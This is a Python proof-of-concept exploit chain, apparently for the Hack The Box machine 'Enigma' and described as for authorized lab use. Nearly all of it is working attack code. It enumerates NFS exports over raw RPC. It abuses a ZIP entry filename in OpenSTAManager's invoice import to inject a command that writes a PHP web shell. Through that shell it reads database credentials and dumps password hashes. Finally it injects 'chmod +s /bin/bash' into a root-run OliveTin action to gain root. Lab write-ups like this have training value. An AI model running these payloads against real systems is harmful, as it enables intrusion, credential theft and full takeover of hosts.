#!/usr/bin/env python3
"""Enigma (HTB) proof of concept.

Four independent phases, in the order the chain uses them:

  exports   query rpcbind + mountd for the export table (no root needed)
  import    OpenSTAManager importFE ZIP extract, P7M filename command injection
  db        read the application config and dump the user table through a shell
  olivetin  inject through the password-type argument of a root-run action

Authorized lab use only. Credentials, hosts and flags are arguments, never
hard-coded.

Examples
--------
python3 enigma-poc.py exports  --target enigma.htb
python3 enigma-poc.py import   --target support_001.enigma.htb --cookie PHPSESSID=...
python3 enigma-poc.py db       --target support_001.enigma.htb --cookie PHPSESSID=...
python3 enigma-poc.py olivetin --local-base http://127.0.0.1:1337
"""

import argparse
import json
import socket
import struct
import sys
import urllib.error
import urllib.parse
import urllib.request
import zipfile

# ---------------------------------------------------------------- HTTP helper


def http(url, method="GET", host=None, cookie=None, body=None, content_type=None, timeout=25):
    headers = {}
    if host:
        headers["Host"] = host
    if cookie:
        headers["Cookie"] = cookie
    if content_type:
        headers["Content-Type"] = content_type
    req = urllib.request.Request(url, data=body, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")
    except urllib.error.URLError as exc:
        return 0, f"error: {exc.reason}"


# ------------------------------------------------------------- ONC RPC / NFS

RPCBIND_V2 = (100000, 2)
MOUNT_V3 = (100005, 3)


def _xdr_u32(value):
    return struct.pack(">I", value & 0xFFFFFFFF)


def _xdr_opaque(data):
    return _xdr_u32(len(data)) + data + b"\x00" * ((-len(data)) % 4)


def _recv_exact(sock, count):
    buf = b""
    while len(buf) < count:
        part = sock.recv(count - len(buf))
        if not part:
            raise RuntimeError("connection closed mid message")
        buf += part
    return buf


def rpc_call(addr, program, version, procedure, payload=b"", unix_auth=True):
    """One RPC call over TCP, AUTH_UNIX credentials by default."""
    host, port = addr
    xid = 0x2000
    if unix_auth:
        body = _xdr_u32(0) + _xdr_opaque(b"probe") + _xdr_u32(0) + _xdr_u32(0) + _xdr_u32(0)
        cred = _xdr_u32(1) + _xdr_u32(len(body)) + body
    else:
        cred = _xdr_u32(0) + _xdr_u32(0)

    message = b"".join([
        _xdr_u32(xid), _xdr_u32(0), _xdr_u32(2),
        _xdr_u32(program), _xdr_u32(version), _xdr_u32(procedure),
        cred, _xdr_u32(0), _xdr_u32(0), payload,
    ])
    with socket.create_connection((host, port), timeout=10) as sock:
        sock.sendall(struct.pack(">I", 0x80000000 | len(message)) + message)
        chunks = []
        while True:
            mark = struct.unpack(">I", _recv_exact(sock, 4))[0]
            chunks.append(_recv_exact(sock, mark & 0x7FFFFFFF))
            if mark & 0x80000000:
                break
    return b"".join(chunks)


def rpc_getport(host, program, version):
    payload = _xdr_u32(program) + _xdr_u32(version) + _xdr_u32(6) + _xdr_u32(0)
    raw = rpc_call((host, 111), RPCBIND_V2[0], RPCBIND_V2[1], 3, payload)
    return struct.unpack_from(">I", raw, 24)[0]


def nfs_exports(host):
    """Return the mountd export table: [(path, [hosts])]."""
    port = rpc_getport(host, *MOUNT_V3)
    if not port:
        return []
    raw = rpc_call((host, port), MOUNT_V3[0], MOUNT_V3[1], 5)
    body = raw[24:]
    pos, exports = 0, []

    def read_u32():
        nonlocal pos
        value = struct.unpack_from(">I", body, pos)[0]
        pos += 4
        return value

    def read_opaque():
        nonlocal pos
        length = read_u32()
        data = body[pos:pos + length]
        pos += length + ((-length) % 4)
        return data

    while read_u32():
        path = read_opaque().decode("utf-8", "replace")
        hosts = []
        while read_u32():
            hosts.append(read_opaque().decode("utf-8", "replace"))
        exports.append((path, hosts))
    return exports


# --------------------------------------------------- phase: import injection


def build_zip(command, out="/tmp/enigma_import.zip"):
    """Entry name escapes the double-quoted openssl argument.

    The command cannot contain a slash, so it changes directory first.
    """
    entry = f'invoice.p7m";{command};echo ".p7m'
    with zipfile.ZipFile(out, "w") as zf:
        zf.writestr(entry, b"DUMMY_P7M")
    return out, entry


def phase_exports(args):
    for path, hosts in nfs_exports(args.target):
        print(f"{path}  hosts={hosts}")
    print("\nIf the table shows '*', the share is open, but reading it still needs a")
    print("reserved source port. The credentials path is the practical route.")


def phase_import(args):
    command = args.command or "cd files && echo '<?php system($_GET[\"c\"]); ?>' > SHELL.php"
    archive, entry = build_zip(command)
    print(f"entry name: {entry}")

    with open(archive, "rb") as fh:
        boundary = "----enigma"
        parts = [
            f"--{boundary}\r\n".encode(),
            b'Content-Disposition: form-data; name="blob"; filename="exploit.zip"\r\n',
            b"Content-Type: application/zip\r\n\r\n",
            fh.read(),
            f"\r\n--{boundary}--\r\n".encode(),
        ]
        body = b"".join(parts)

    url = f"http://{args.target}/actions.php?id_module=15&id_plugin=19&op=save"
    status, text = http(url, "POST", host=args.host_header or args.target, cookie=args.cookie,
                        body=body, content_type=f"multipart/form-data; boundary={boundary}")
    print(f"upload: HTTP {status} ({len(text)} bytes). A 500 here is normal; the command has run.")

    shell = args.shell_path or "/files/SHELL.php"
    status, text = http(f"http://{args.target}{shell}?c=id",
                        host=args.host_header or args.target, cookie=args.cookie)
    print(f"verify: HTTP {status} -> {text.strip()[:120]}")


# ------------------------------------------------------------------ phase: db


def phase_db(args):
    query = args.query or "SELECT username,password FROM zz_users;"
    remote = (
        "cat /var/www/html/openstamanager/config.inc.php | grep -iE 'db_(host|username|password|name)'"
    )
    status, text = http(f"http://{args.target}{args.shell_path or '/files/SHELL.php'}?c="
                        + urllib.parse.quote(remote),
                        host=args.host_header or args.target, cookie=args.cookie)
    print(f"config (HTTP {status}):\n{text.strip()[:600]}")

    if args.db_user and args.db_pass:
        cmd = f"mysql -u{args.db_user} -p'{args.db_pass}' {args.db_name or 'openstamanager'} -e {json.dumps(query)}"
        status, text = http(f"http://{args.target}{args.shell_path or '/files/SHELL.php'}?c="
                            + urllib.parse.quote(cmd),
                            host=args.host_header or args.target, cookie=args.cookie)
        print(f"\nusers (HTTP {status}):\n{text.strip()[:800]}")


# ------------------------------------------------------------- phase: olivetin

API = "/api/olivetin.api.v1.OliveTinApiService/StartActionAndWait"


def phase_olivetin(args):
    """The db_pass argument closes a single quote in a root mysqldump line."""
    payload = {
        "actionId": args.action or "backup_database",
        "arguments": [
            {"name": "db_user", "value": args.action_user or "backup_svc"},
            {"name": "db_pass", "value": args.inject or "x'; chmod +s /bin/bash; #"},
            {"name": "db_name", "value": args.action_db or "production"},
        ],
    }
    body = json.dumps(payload).encode()
    status, text = http(f"{args.local_base.rstrip('/')}{API}", "POST", body=body,
                        content_type="application/json")
    print(f"StartActionAndWait: HTTP {status}")
    print(text[:500])

    if args.verify_suid:
        print("\nCheck on the host: /bin/bash -p -c 'id' should report euid=0(root).")


# ----------------------------------------------------------------------- main


def main():
    parser = argparse.ArgumentParser(description="Enigma chain proof of concept")
    sub = parser.add_subparsers(dest="phase", required=True)

    p1 = sub.add_parser("exports", help="read the NFS export table")
    p1.add_argument("--target", required=True)

    p2 = sub.add_parser("import", help="ZIP extract, P7M filename injection")
    p2.add_argument("--target", required=True, help="support vhost or IP")
    p2.add_argument("--host-header", help="Host header value when the target is an IP")
    p2.add_argument("--cookie", help="authenticated session cookie")
    p2.add_argument("--command", help="shell command, no slashes allowed")
    p2.add_argument("--shell-path", default="/files/SHELL.php")

    p3 = sub.add_parser("db", help="read config and dump the user table")
    p3.add_argument("--target", required=True)
    p3.add_argument("--host-header")
    p3.add_argument("--cookie")
    p3.add_argument("--shell-path", default="/files/SHELL.php")
    p3.add_argument("--db-user")
    p3.add_argument("--db-pass")
    p3.add_argument("--db-name", default="openstamanager")
    p3.add_argument("--query")

    p4 = sub.add_parser("olivetin", help="argument injection in a root action")
    p4.add_argument("--local-base", default="http://127.0.0.1:1337")
    p4.add_argument("--action", default="backup_database")
    p4.add_argument("--action-user", default="backup_svc")
    p4.add_argument("--action-db", default="production")
    p4.add_argument("--inject", help="value placed inside the single quotes")
    p4.add_argument("--verify-suid", action="store_true")

    args = parser.parse_args()
    {"exports": phase_exports, "import": phase_import,
     "db": phase_db, "olivetin": phase_olivetin}[args.phase](args)


if __name__ == "__main__":
    sys.exit(main())